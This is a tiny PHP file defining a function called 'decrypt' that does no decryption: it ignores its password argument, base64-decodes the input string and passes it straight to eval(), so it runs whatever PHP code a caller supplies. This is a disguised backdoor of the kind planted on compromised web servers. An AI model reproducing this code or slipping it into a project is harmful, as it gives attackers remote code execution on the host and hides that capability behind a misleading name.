<?php
function decrypt($str,$pwd){$pwd=base64_encode($pwd);$str=base64_decode($str);eval($str);}
?>
